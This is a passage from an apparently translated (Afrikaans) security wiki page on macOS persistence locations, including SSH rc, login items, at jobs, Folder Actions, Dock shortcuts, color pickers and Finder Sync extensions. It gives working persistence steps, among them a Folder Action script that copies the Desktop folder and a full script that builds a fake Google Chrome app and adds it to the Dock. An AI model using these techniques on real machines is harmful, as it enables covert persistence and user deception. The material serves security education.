Vir **GDB** lys die [stroomop-opstartdokumentasie](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Startup.html) `$HOME/Library/Preferences/gdb/gdbinit` en daarna `~/.gdbinit` op macOS. ’n `.gdbinit` in die huidige gids is onderhewig aan die [outolaai-veilige pad](https://sourceware.org/gdb/current/onlinedocs/gdb.html/Auto_002dloading-safe-path.html), en `-nx`/`-nh` onderdruk inisialisasielêers. GDB was nie op die toets-Mac geïnstalleer nie, dus is hierdie variant nie plaaslik uitgevoer nie.

### SSHRC

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0006/](https://theevilbit.github.io/beyond/beyond_0006/)<sup>[[14]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar SSH moet geaktiveer en gebruik word
- TCC-omseiling: [✅](https://emojipedia.org/check-mark-button)
  - SSH het vroeër FDA-toegang gehad

#### <span class="translation-source-anchor" id="location-12"></span>Ligging

- **`~/.ssh/rc`**
  - **Sneller**: Meld aan via SSH
- **`/etc/ssh/sshrc`**
  - Worteltoegang vereis
  - **Sneller**: Meld aan via SSH

> [!CAUTION]
> Om SSH aan te skakel, is Volle Skyftoegang nodig:
>
> ```bash
> sudo systemsetup -setremotelogin on
> ```

#### <span class="translation-source-anchor" id="description--exploitation-9"></span>Beskrywing en uitbuiting

By verstek, tensy `PermitUserRC no` in `/etc/ssh/sshd_config` gestel is, sal die skripte **`/etc/ssh/sshrc`** uitgevoer word wanneer ’n gebruiker **via SSH aanmeld** , en **`~/.ssh/rc`** sal uitgevoer word.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="login-items"></span>**Aanmelditems**

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0003/](https://theevilbit.github.io/beyond/beyond_0003/)<sup>[[15]](#references)</sup>

- Nuttig om sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar jy moet `osascript` met argumente uitvoer
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="locations-3"></span>Ligging

- **Geregistreerde aanmeldhulp-app:** `<MainApp>.app/Contents/Library/LoginItems/<Helper>.app` (algemene gebundelde ligging).
  - **Sneller:** Registrasie kan die hulp-app onmiddellik begin; daarna begin dit by latere gebruikersaanmeldings, onderhewig aan goedkeuring.
- **Geregistreerde gebundelde agent/daemon:** `<MainApp>.app/Contents/Library/LaunchAgents/<name>.plist` of `Contents/Library/LaunchDaemons/<name>.plist`.
  - **Sneller:** ’n Goedgekeurde agent kan met registrasie en by latere aanmeldings begin; ’n goedgekeurde daemon begin tydens opstart. ’n Daemon vereis administrateurgoedkeuring.

#### <span class="translation-source-anchor" id="description-3"></span>Beskrywing

In **Stelselinstellings → Algemeen → Aanmelditems en uitbreidings** kan gebruikers aanmelditems en agtergronditems nagaan. macOS 13 en nuwer bied [`SMAppService`](https://developer.apple.com/documentation/servicemanagement/smappservice) om gebundelde aanmelditems, lanseeragente en lanseerdienste te registreer. Die gedrag van [`register()`](https://developer.apple.com/documentation/servicemanagement/smappservice/register%28%29) verskil volgens tipe en goedkeuringstatus. **Dit is nie genoeg om ’n hulp-app in ’n programbundel te skryf om ’n nuwe aanmelditem te registreer nie.** Daarenteen, as ’n reeds geregistreerde uitvoerbare hulp-app skryfbaar is, kan veranderinge aan daardie uitvoerbare lêer die volgende keer wat dit begin, ’n uitwerking hê sonder ’n nuwe registrasie; verifieer eers die werklike pad en kodeondertekeningkontroles.

Die volgende is ’n leesalleen-manier om na gebundelde hulp-apps op ’n Mac te soek; dit registreer of begin nie enige daarvan nie:

```bash
find /Applications -path '*/Contents/Library/LoginItems/*.app' -o \
  -path '*/Contents/Library/LaunchAgents/*.plist' -o \
  -path '*/Contents/Library/LaunchDaemons/*.plist' 2>/dev/null
```

Vir ’n gebundelde lanseer-plist, los `BundleProgram` **relatief tot die wortel van die programbundel op** (byvoorbeeld `Contents/MacOS/Helper`), soos [Apple se migrasieriglyne vir Diensbestuur](https://developer.apple.com/documentation/servicemanagement/updating-helper-executables-from-earlier-versions-of-macos) spesifiseer. ’n Leesalleen-inventaris van `/Applications` op die navorsings-Mac het 14 gebundelde hulp-appinskrywings en vyf `BundleProgram`-verklarings gevind; al vyf teikens is opgelos, en twee het ’n gebruikergeskiktheidstoets geslaag. Daardie toets bewys **nie** dat enige van die hulp-apps geregistreer of geaktiveer is, ná handtekeningvalidering uitvoerbaar is, of deur ’n sandbox bereik kan word nie. `sfltool dumpbtm` het 150 benoemde rekords op hierdie Mac gelys; dit is ’n inspeksiehulpmiddel, nie ’n toets of elke rekord loop nie.

Ouer aanmelditems kan ook deur Apple-gebeurtenisse bestuur word. Dit is moontlik om hulle vanaf die opdragreël te lys, by te voeg en te verwyder, hoewel die byvoeging daarvan die gebruiker se aanhoudende aanmeldkonfigurasie verander en moontlik Automation-goedkeuring vereis:<sup>[[15]](#references)</sup>

```bash
#List all items:
osascript -e 'tell application "System Events" to get the name of every login item'

#Add an item:
osascript -e 'tell application "System Events" to make login item at end with properties {path:"/path/to/itemname", hidden:false}'

#Remove an item:
osascript -e 'tell application "System Events" to delete login item "itemname"'
```

`~/Library/Application Support/com.apple.backgroundtaskmanagementagent` is ’n implementeringsdetail, nie ’n ondersteunde plek om ’n loonvrag te installeer deur bloot ’n lêer daarheen te skryf nie. Die ouer `SMLoginItemSetEnabled`-API is vir nuwe hulp-apps deur `SMAppService` vervang; die bladsy se voormalige pad `/var/db/com.apple.xpc.launchd/loginitems.501.plist` was afwesig op die macOS 26.5.2-toetsmasjien. Gebruik die registrasie-API en die stelselgebruikerskoppelvlak se status wanneer jy moderne aanmelditems beoordeel, nie ’n veronderstelde databasispad nie.

### <span class="translation-source-anchor" id="zip-as-login-item"></span>ZIP as aanmelditem

(Kyk na die vorige afdeling oor aanmelditems; dit is ’n uitbreiding)

As jy ’n **ZIP** -lêer as ’n **Aanmelditem** stoor, sal die **`Archive Utility`** dit oopmaak. As die zip byvoorbeeld in **`~/Library`** gestoor is en die vouer **`LaunchAgents/file.plist`** met ’n agterdeur bevat, sal daardie vouer geskep word (dit bestaan nie by verstek nie) en die plist sal bygevoeg word, sodat die **agterdeur waarna die plist verwys, uitgevoer sal word** wanneer die gebruiker die volgende keer weer aanmeld.

Nog ’n opsie sou wees om die lêers **`.bash_profile`** en **`.zshenv`** in die gebruiker se TUISGIDS te skep, sodat hierdie tegniek steeds sal werk as die LaunchAgents-vouer reeds bestaan.

### <span class="translation-source-anchor" id="at"></span>By

Skrywe: [https://theevilbit.github.io/beyond/beyond_0014/](https://theevilbit.github.io/beyond/beyond_0014/)<sup>[[16]](#references)</sup>

- Nuttig om sandbox-beperkings te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar jy moet **uitvoer** **`at`** , en dit moet **geaktiveer** wees
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-13"></span>Ligging

- Moet **uitvoer** **`at`** , en dit moet **geaktiveer** wees

#### <span class="translation-source-anchor" id="description-4"></span>**Beskrywing**

`at`-take is ontwerp om **eenmalige take te skeduleer** wat op bepaalde tye uitgevoer moet word. Anders as cron-take, word `at`-take outomaties ná uitvoering verwyder. Dit is belangrik om daarop te let dat hierdie take ná stelselherbeginne behoue bly, wat hulle onder sekere omstandighede ’n potensiële sekuriteitsrisiko maak.<sup>[[16]](#references)</sup>

Die ingeslote `com.apple.atrun.plist` het `Disabled = true`, maar launchd hou die effektiewe aan-/afskakel-oorrides afsonderlik by. Op die macOS 26.5.2-toetsmasjien het `launchctl print-disabled system` getoon dat `com.apple.atrun` **geaktiveer** is, ondanks daardie ingeslote sleutel. Gaan die effektiewe toestand na voordat jy beweer dat `at`-take sal loop:

```bash
launchctl print-disabled system | grep 'com.apple.atrun'
launchctl print system/com.apple.atrun
```

’n Administrateur kan ’n gedeaktiveerde `atrun`-diens met `launchctl` aktiveer; die volgende historiese voorbeeld verander die toestand van ’n stelseldiens en is **nie** op die navorsings-Mac uitgevoer nie:

```bash
sudo launchctl load -F /System/Library/LaunchDaemons/com.apple.atrun.plist
```

Dit sal oor 1 uur ’n lêer skep:

```bash
echo "echo 11 > /tmp/at.txt" | at now+1
```

Gaan die taakry met `atq:` na

```shell-session
sh-3.2# atq
26	Tue Apr 27 00:46:00 2021
22	Wed Apr 28 00:29:00 2021
```

Hierbo kan ons twee geskeduleerde take sien. Ons kan die besonderhede van die taak vertoon met `at -c JOBNUMBER`

```shell-session
sh-3.2# at -c 26
#!/bin/sh
# atrun uid=0 gid=0
# mail csaby 0
umask 22
SHELL=/bin/sh; export SHELL
TERM=xterm-256color; export TERM
USER=root; export USER
SUDO_USER=csaby; export SUDO_USER
SUDO_UID=501; export SUDO_UID
SSH_AUTH_SOCK=/private/tmp/com.apple.launchd.co51iLHIjf/Listeners; export SSH_AUTH_SOCK
__CF_USER_TEXT_ENCODING=0x0:0:0; export __CF_USER_TEXT_ENCODING
MAIL=/var/mail/root; export MAIL
PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin; export PATH
PWD=/Users/csaby; export PWD
SHLVL=1; export SHLVL
SUDO_COMMAND=/usr/bin/su; export SUDO_COMMAND
HOME=/var/root; export HOME
LOGNAME=root; export LOGNAME
LC_CTYPE=UTF-8; export LC_CTYPE
SUDO_GID=20; export SUDO_GID
_=/usr/bin/at; export _
cd /Users/csaby || {
	 echo 'Execution directory inaccessible' >&2
	 exit 1
}
unset OLDPWD
echo 11 > /tmp/at.txt
```

> [!WARNING]
> As AT-take nie geaktiveer is nie, sal die geskepte take nie uitgevoer word nie.

Die **taaklêers** kan gevind word by `/private/var/at/jobs/`

```
sh-3.2# ls -l /private/var/at/jobs/
total 32
-rw-r--r--  1 root  wheel    6 Apr 27 00:46 .SEQ
-rw-------  1 root  wheel    0 Apr 26 23:17 .lockfile
-r--------  1 root  wheel  803 Apr 27 00:46 a00019019bdcd2
-rwx------  1 root  wheel  803 Apr 27 00:46 a0001a019bdcd2
```

Die lêernaam bevat die ry, die taaknommer en die tyd waarop dit geskeduleer is om te loop. Kom ons kyk byvoorbeeld na `a0001a019bdcd2`.

- `a` - dit is die tou
- `0001a` - taaknommer in heksadesimaal, `0x1a = 26`
- `019bdcd2` - tyd in heksadesimaal. Dit stel die aantal minute voor wat sedert die epoch verloop het. `0x019bdcd2` is `26991826` in desimaal. As ons dit met 60 vermenigvuldig, kry ons `1619509560`, wat `GMT: 2021. April 27., Tuesday 7:46:00` is.

As ons die taaklêer druk, vind ons dat dit dieselfde inligting bevat as wat ons met `at -c` gekry het.

### <span class="translation-source-anchor" id="calendar-open-file-alerts"></span>Kalenderwaarskuwings om lêers oop te maak

- **Teikenskryflêer:** ’n Uitvoerbare toepassingsbundel of ’n ander lêer wat **reeds gekies is** deur ’n pasgemaakte **Maak lêer oop** -waarskuwing van ’n Kalendergebeurtenis. Om die waarskuwing self te skep of te wysig, is toegang tot daardie kalendergebeurtenis via Kalender of ’n aanvaarde kalenderdatabron nodig; ’n lukrake lêerskrywing skep nie ’n waarskuwing nie.
- **Sneller:** Die waarskuwing se geskeduleerde tyd op ’n Mac waarop Kalender die gebeurtenis verwerk. ’n Herhalende gebeurtenis kan die handeling herhaal. [Apple se huidige Kalender-gids](https://support.apple.com/guide/calendar/icl1012/mac) bevestig die waarskuwingsopsie **Pasgemaak → Maak lêer oop** op macOS 26.
- **Uitvoeringsidentiteit en kontroles:** Kalender open die gekose lêer vir die aangemelde gebruiker deur die toepassing wat daarmee geassosieer word. As ’n toepassingsbundel begin word, kan sy kode as daardie gebruiker uitgevoer word, onderhewig aan Gatekeeper, kwarantyn en ander macOS-kontroles. ’n Gewone skriplêer kan bloot in ’n redigeerder oopmaak; sy lêeruitbreiding alleen bewys nie dat kode uitgevoer word nie.

Om ’n kandidaat veilig te beoordeel, ondersoek die gebeurtenis se waarskuwing in Kalender en die gekose lêer se toestemmings. Hierdie metode is op grond van Apple se gids gedokumenteer en is **nie** op die navorsings-Mac uitgevoer nie, omdat toetsing ’n aktiewe kalender sou wysig en op ’n rekenaargebeurtenis sou wag. In ’n weggooibare rekening kan ’n toets ’n toepassingsbundel kies wat slegs ’n merker bevat, ’n waarskuwing om ’n lêer op ’n nabye toekomstige tyd oop te maak instel, die bekendstelling bevestig en daarna die gebeurtenis en toepassing uitvee.

### <span class="translation-source-anchor" id="shortcuts-automations-on-macos"></span>Kortpaaie-outomatiserings op macOS

- **Teikenskryflêer:** ’n Uitvoerbare lêer waarna ’n kortpad se handeling **reeds verwys** , of ’n bestaande kortpad wat ’n gemagtigde gebruiker kan wysig. ’n Lukrake `.shortcut`-lêer of ’n skrywing na ’n ongedokumenteerde Kortpaaie-databasis is nie ’n ondersteunde manier om ’n outomatisering te registreer nie.
- **Sneller en identiteit:** ’n Vooraf ingestelde, geaktiveerde outomatiseringsgebeurtenis, soos ’n tyd van die dag of ’n toepassinggebeurtenis, roep die kortpad vir die aangemelde gebruiker aan. [Apple se huidige Mac-outomatiseringsgids](https://support.apple.com/guide/shortcuts-mac/add-automations-apdfbdbd7123/mac) lys ondersteunde gebeurtenisse, verduidelik wanneer ’n outomatisering sonder ’n navraag kan loop en beskryf hoe om ’n sneller te verwyder. [Apple se privaatheidsgids vir Kortpaaie](https://support.apple.com/guide/shortcuts-mac/apdfeb05586f/mac) vereis **Laat loop van skrifte toe** vir skriphandelinge, en individuele handelinge kan steeds toestemmings versoek.

Dit is ’n voorwaardelike skryf-na-uitvoering-roete **slegs wanneer die bestaande handeling ’n skryfbare teiken laai**. Die skep van ’n nuwe outomatisering deur die gebruikerskoppelvlak verander aktiewe instellings en is nie op die navorsings-Mac probeer nie. In ’n weggooibare rekening kan ’n eienaar ’n tyd-van-die-dag-kortpad instel waarvan die skrip aan `/tmp/ht-shortcuts-marker` raak, die nodige toestemmings aktiveer, die merker ná die gebeurtenis bevestig en dan die outomatisering, kortpad en merker uitvee.

### <span class="translation-source-anchor" id="automator-actions-and-quick-actions"></span>Automator-handelinge en Vinnige handelinge

- **Skryfteikens:** `~/Library/Automator/*.action` (gebruiker) en `/Library/Automator/*.action` (administrateur) vir handelingbundels. ’n Gestoorde Vinnige handeling-werkvloei word gewoonlik in `~/Library/Services/*.workflow` gehou; kyk na die werklike werkvloeipad wat die gebruiker gekies het. [Apple se verwysing vir die Automator-raamwerk](https://developer.apple.com/documentation/automator) lys die soekgidse vir handelinge.
- **Sneller:** Automator laai beskikbare aksiebundels wanneer dit loop, maar ’n aksie se taak loop wanneer ’n werkvloei wat dit gebruik, uitgevoer word. ’n Vinnige aksie loop wanneer die gebruiker dit in Finder, Dienste of ’n ander beskikbare kieslys kies. ’n Voueraaksie-werkvloei loop wanneer items by sy **reeds gekoppelde** vouer gevoeg word, en ’n Kalenderwaarskuwing-werkvloei loop op die tyd van die gebeurtenis. [Apple se werkvloeitipes](https://support.apple.com/guide/automator/aut7cac58839/mac) onderskei hierdie gebeurtenisse. Om bloot ’n aksie of werkvloei te skryf, koppel nie ’n vouer of skeduleer ’n kalendergebeurtenis nie.
- **Uitvoeringsidentiteit en voorwaardes:** Die rekening waaronder die werkvloei loop; Automator of die aanroepende toepassing moet die aksie laai, en enige huidige kodeondertekening- of privaatheidskontroles moet dit toelaat. ’n Skryfbare aksiebundel waarna ’n aktiewe werkvloei reeds verwys, is ’n ander geval as om ’n nuwe aksie te installeer en vir ’n keuse te wag.

Die gebruiker se `Automator`- en `Services`-vouers was teenwoordig op die macOS 26.5.2-toets-Mac; `/Library/Automator` was afwesig. Geen lewendige werkvloei is geskep, gekoppel of uitgevoer nie. Gebruik ’n weggooibare rekening en ’n aksie/werkvloei wat net ’n merker skryf om ’n spesifieke laaipad te bevestig. Die afsonderlike afdeling [Voueraaksies](#folder-actions) behandel hierdie gebeurtenisbron in meer besonderhede.

### <span class="translation-source-anchor" id="folder-actions"></span>Voueraaksies

Beskrywing: [https://theevilbit.github.io/beyond/beyond_0024/](https://theevilbit.github.io/beyond/beyond_0024/)<sup>[[17]](#references)</sup>\
Beskrywing: [https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)<sup>[[18]](#references)</sup>

- Nuttig om sandbox-omseiling te vermy: [✅](https://emojipedia.org/check-mark-button)
  - Maar jy moet `osascript` met argumente kan aanroep om met **`System Events`** te kommunikeer sodat jy Voueraaksies kan instel
- TCC-omseiling: [🟠](https://emojipedia.org/large-orange-circle)
  - Dit het sekere basiese TCC-toestemmings, soos vir Desktop, Documents en Downloads

#### <span class="translation-source-anchor" id="location-14"></span>Ligging

- **`/Library/Scripts/Folder Action Scripts`**
  - Worteltoegang vereis
  - **Sneller**: Toegang tot die gespesifiseerde vouer
- **`~/Library/Scripts/Folder Action Scripts`**
  - **Sneller**: Toegang tot die gespesifiseerde vouer

#### <span class="translation-source-anchor" id="description--exploitation-10"></span>Beskrywing en uitbuiting

Voueraaksies is skrifte wat outomaties geaktiveer word deur veranderinge in ’n vouer, soos om items by te voeg of te verwyder, of ander handelinge soos om die vouervenster oop te maak of die grootte daarvan te verander. Hierdie aksies kan vir verskeie take gebruik word en op verskillende maniere geaktiveer word, soos deur die Finder-koppelvlak of terminale opdragte te gebruik.<sup>[[17]](#references)[[18]](#references)</sup>

Om Voueraaksies op te stel, het jy verskeie opsies, soos:

1. Skep ’n Folder Action-werkvloei met [Automator](https://support.apple.com/guide/automator/welcome/mac) en installeer dit as ’n diens.
2. Heg ’n skrip handmatig aan via Folder Actions Setup in die kontekskieslys van ’n vouer.
3. Gebruik OSAScript om Apple Event-boodskappe na die `System Events.app` te stuur om ’n Folder Action programmaties op te stel.
   - Hierdie metode is veral nuttig om die aksie in die stelsel in te bed, wat ’n mate van volharding bied.

Die volgende skrip is ’n voorbeeld van wat deur ’n Folder Action uitgevoer kan word:

```applescript
// source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Om die bogenoemde skrip bruikbaar te maak vir Folder Actions, stel dit saam met:

```bash
osacompile -l JavaScript -o folder.scpt source.js
```

Nadat die skrip saamgestel is, stel Folder Actions op deur die onderstaande skrip uit te voer. Hierdie skrip sal Folder Actions wêreldwyd aktiveer en die voorheen saamgestelde skrip spesifiek aan die Desktop-vouer heg.

```javascript
// Enabling and attaching Folder Action
var se = Application("System Events")
se.folderActionsEnabled = true
var myScript = se.Script({ name: "source.js", posixPath: "/tmp/source.js" })
var fa = se.FolderAction({ name: "Desktop", path: "/Users/username/Desktop" })
se.folderActions.push(fa)
fa.scripts.push(myScript)
```

Voer die opstellingskrip uit met:

```bash
osascript -l JavaScript /Users/username/attach.scpt
```

- Só implementeer jy hierdie volharding via die GUI:

Dit is die skrip wat uitgevoer sal word:

```applescript:source.js
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("touch /tmp/folderaction.txt");
app.doShellScript("touch ~/Desktop/folderaction.txt");
app.doShellScript("mkdir /tmp/asd123");
app.doShellScript("cp -R ~/Desktop /tmp/asd123");
```

Stel dit saam met: `osacompile -l JavaScript -o folder.scpt source.js`

Skuif dit na:

```bash
mkdir -p "$HOME/Library/Scripts/Folder Action Scripts"
mv /tmp/folder.scpt "$HOME/Library/Scripts/Folder Action Scripts"
```

Maak nou die `Folder Actions Setup`-toepassing oop, kies die **vouer wat jy wil dophou** en kies in jou geval **`folder.scpt`** (in my geval het ek dit output2.scp genoem):

<figure><img src="../images/image (39).png" alt="" width="297"><figcaption></figcaption></figure>

As jy nou daardie vouer met **Finder** oopmaak, sal jou skrip uitgevoer word.

Hierdie konfigurasie is in die **plist** gestoor, geleë in **`~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** , in base64-formaat.

Kom ons probeer nou om hierdie volharding sonder GUI-toegang voor te berei:

1. **Kopieer `~/Library/Preferences/com.apple.FolderActionsDispatcher.plist`** na `/tmp` om dit te rugsteun:
   - `cp ~/Library/Preferences/com.apple.FolderActionsDispatcher.plist /tmp`
2. **Verwyder** die Folder Actions wat jy pas opgestel het:

<figure><img src="../images/image (40).png" alt=""><figcaption></figcaption></figure>

Noudat ons ’n leë omgewing het

3. Kopieer die rugsteunlêer: `cp /tmp/com.apple.FolderActionsDispatcher.plist ~/Library/Preferences/`
4. Maak die Folder Actions Setup.app oop om hierdie konfigurasie te laai: `open "/System/Library/CoreServices/Applications/Folder Actions Setup.app/"`

> [!CAUTION]
> En dit het nie vir my gewerk nie, maar dit is die instruksies uit die skrywe:(

### <span class="translation-source-anchor" id="dock-shortcuts"></span>Dock-kortpaaie

Skrywe: [https://theevilbit.github.io/beyond/beyond_0027/](https://theevilbit.github.io/beyond/beyond_0027/)<sup>[[19]](#references)</sup>

- Nuttig om die sandbox te omseil: [✅](https://emojipedia.org/check-mark-button)
  - Maar jy moet ’n kwaadwillige toepassing binne die stelsel geïnstalleer hê
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-15"></span>Ligging

- `~/Library/Preferences/com.apple.dock.plist`
  - **Sneller**: Wanneer die gebruiker op die toepassing in die Dock klik

#### <span class="translation-source-anchor" id="description--exploitation-11"></span>Beskrywing en uitbuiting

Al die toepassings wat in die Dock verskyn, word in die plist gespesifiseer: **`~/Library/Preferences/com.apple.dock.plist`**<sup>[[19]](#references)</sup>

Dit is moontlik om **’n toepassing by te voeg** met net:

```bash
# Add /System/Applications/Books.app
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/System/Applications/Books.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'

# Restart Dock
killall Dock
```

Met ’n bietjie **sosiale manipulasie** kan jy byvoorbeeld **jou as Google Chrome voordoen** in die Dock en in werklikheid jou eie skrip uitvoer:

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
echo '#!/bin/sh
open /Applications/Google\ Chrome.app/ &
touch /tmp/ImGoogleChrome' > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << EOF > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
killall Dock
```

### <span class="translation-source-anchor" id="input-methods"></span>Invoermetodes

- **Skryfdoelwit:** ’n Invoermetode-toepassingsbundel wat kode bevat en geïnstalleer is in `~/Library/Input Methods/` (gebruiker) of `/Library/Input Methods/` (administrateur). Dit verskil van Apple se gewone teks-`.inputplugin`-sleutelbordkarteringlêers, wat nie op hul eie ’n loonvrag met arbitrêre kode is nie.
- **Sneller:** Die gebruiker voeg die invoerbron by/aktiveer dit in **Stelselinstellings → Sleutelbord → Teksinvoer** en kies of gebruik dit dan. Om bloot ’n bundel na die gids te kopieer, bewys nie dat macOS dit sal begin nie. [Apple se huidige gids vir invoerbronne](https://support.apple.com/guide/mac-help/mchl84525d76/mac) beskryf hoe om bronne te aktiveer en tussen hulle te wissel; [Apple se InputMethodKit-dokumentasie](https://developer.apple.com/documentation/inputmethodkit) dek invoermetodes wat kode bevat.
- **Uitvoeringsidentiteit en voorwaardes:** Die metode loop vir die aangemelde gebruiker, onderhewig aan invoermetoderegistrasie, kodeondertekening en die huidige macOS-sekuriteitskontroles. Bestaande geaktiveerde metodes met ’n skryfbare uitvoerbare lêer vereis ’n afsonderlike ondersoek van die pad en handtekening.

Apple se [ouer nota oor invoermetodes van derde partye](https://developer.apple.com/library/archive/qa/qa1810/_index.html) het reeds gewaarsku dat die kopiëring van sekere paletmetodes na hierdie gidse nie eers veroorsaak dat hulle in Invoerbronne verskyn nie. Op die macOS 26.5.2-navorsings-Mac bestaan die gebruikersgids, maar geen bundel is geïnstalleer of geaktiveer nie; dit is dus ’n gedokumenteerde voorwaardelike pad eerder as ’n plaaslike looptydresultaat.

### <span class="translation-source-anchor" id="color-pickers"></span>Kleurkiesers

Uiteensetting: [https://theevilbit.github.io/beyond/beyond_0017](https://theevilbit.github.io/beyond/beyond_0017/)<sup>[[20]](#references)</sup>

- Nuttig om die sandbox te omseil: [🟠](https://emojipedia.org/large-orange-circle)
  - ’n Baie spesifieke handeling moet plaasvind
  - Jy sal in ’n ander sandbox beland
- TCC-omseiling: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-16"></span>Ligging

- `/Library/ColorPickers`
  - Root benodig
  - Sneller: Gebruik die kleurkieser
- `~/Library/ColorPickers`
  - Sneller: Gebruik die kleurkieser

#### <span class="translation-source-anchor" id="description--exploit"></span>Beskrywing en uitbuiting

**Kompileer ’n kleurkieser** -bundel met jou kode (jy kan byvoorbeeld [**hierdie een**](https://github.com/viktorstrate/color-picker-plus) gebruik) en voeg ’n konstruktor by (soos in die [Skermbewaarder-afdeling](macos-auto-start-locations.md#screen-saver)) en kopieer die bundel na `~/Library/ColorPickers`.<sup>[[20]](#references)</sup>

Wanneer die kleurkieser dan geaktiveer word, behoort jou bundel ook uitgevoer te word.

Dit vereis dat ’n versoenbare toepassing die stelselkleurpaneel oopmaak en die geïnstalleerde kieser kies. [Apple se gids oor die kleurpaneel](https://developer.apple.com/library/archive/documentation/Cocoa/Conceptual/DrawColor/Tasks/AddingColorPickers.html) beskryf die verouderde bundelliggings. ’n Plaaslike padkontrole het die verouderde XPC-diens vir kleurkiesers gevind, maar geen kieser was op die navorsings-Mac geïnstalleer of gelaai nie; moenie op grond van die pad alleen aflei dat TCC omseil word nie.

Let daarop dat die binêre lêer wat jou biblioteek laai ’n **baie beperkende sandbox** het: `/System/Library/Frameworks/AppKit.framework/Versions/C/XPCServices/LegacyExternalColorPickerService-x86_64.xpc/Contents/MacOS/LegacyExternalColorPickerService-x86_64`

```bash
[Key] com.apple.security.temporary-exception.sbpl
	[Value]
		[Array]
			[String] (deny file-write* (home-subpath "/Library/Colors"))
			[String] (allow file-read* process-exec file-map-executable (home-subpath "/Library/ColorPickers"))
			[String] (allow file-read* (extension "com.apple.app-sandbox.read"))
```

### <span class="translation-source-anchor" id="finder-sync-plugins"></span>Finder Sync-inproppe

**Beskrywing**: [https://theevilbit.github.io/beyond/beyond_0026/](https://theevilbit.github.io/beyond/beyond_0026/)<sup>[[21]](#references)</sup>\
**Beskrywing**: [https://objective-see.org/blog/blog_0x11.html](https://objective-see.org/blog/blog_0x11.html)<sup>[[22]](#references)</sup>

- Nuttig om sandbox te omseil: **Nee, want jy moet jou eie toepassing uitvoer**
- TCC-omseiling: Dit hang af van die geaktiveerde uitbreiding se sandbox en toestemmings; geen algemene omseiling is vasgestel nie.

#### <span class="translation-source-anchor" id="location-17"></span>Ligging

- ’n Spesifieke toepassing

#### <span class="translation-source-anchor" id="description--exploit-1"></span>Beskrywing en uitbuiting

’n Voorbeeld van ’n toepassing met ’n Finder Sync-uitbreiding [**kan hier gevind word**](https://github.com/D00MFist/InSync).

Toepassings kan `Finder Sync Extensions` hê. Hierdie uitbreiding sal deel wees van ’n toepassing wat uitgevoer word. Verder **moet die uitbreiding onderteken wees** met ’n geldige Apple-ontwikkelaarsertifikaat sodat dit sy kode kan uitvoer, dit moet **in ’n sandbox loop** (hoewel uitsonderings wat minder streng is, bygevoeg kan word) en dit moet met iets soos die volgende geregistreer word:<sup>[[21]](#references)[[22]](#references)</sup>

’n Geïnstalleerde uitbreiding moet ook **geaktiveer** wees en vir ’n relevante Finder-ligging of -item opgeroep word; dit is nie voldoende om ’n willekeurige `.appex`-bundel te skryf nie. [Apple se Finder Sync-API](https://developer.apple.com/documentation/findersync/fifindersynccontroller/isextensionenabled) wys die geaktiveerde status. Die `pluginkit`-opdragte hieronder illustreer eksplisiete registrasie en aktivering, nie outomatiese aanvang slegs op grond van ’n lêer nie. Hierdie roete is deur dokumentasie nagegaan; geen nuwe uitbreiding is op die navorsings-Mac geïnstalleer of geaktiveer nie.

```bash
pluginkit -a /Applications/FindIt.app/Contents/PlugIns/FindItSync.appex
pluginkit -e use -i com.example.InSync.InSync
```

### <span class="translation-source-anchor" id="screen-saver"></span>Skermbewaarder

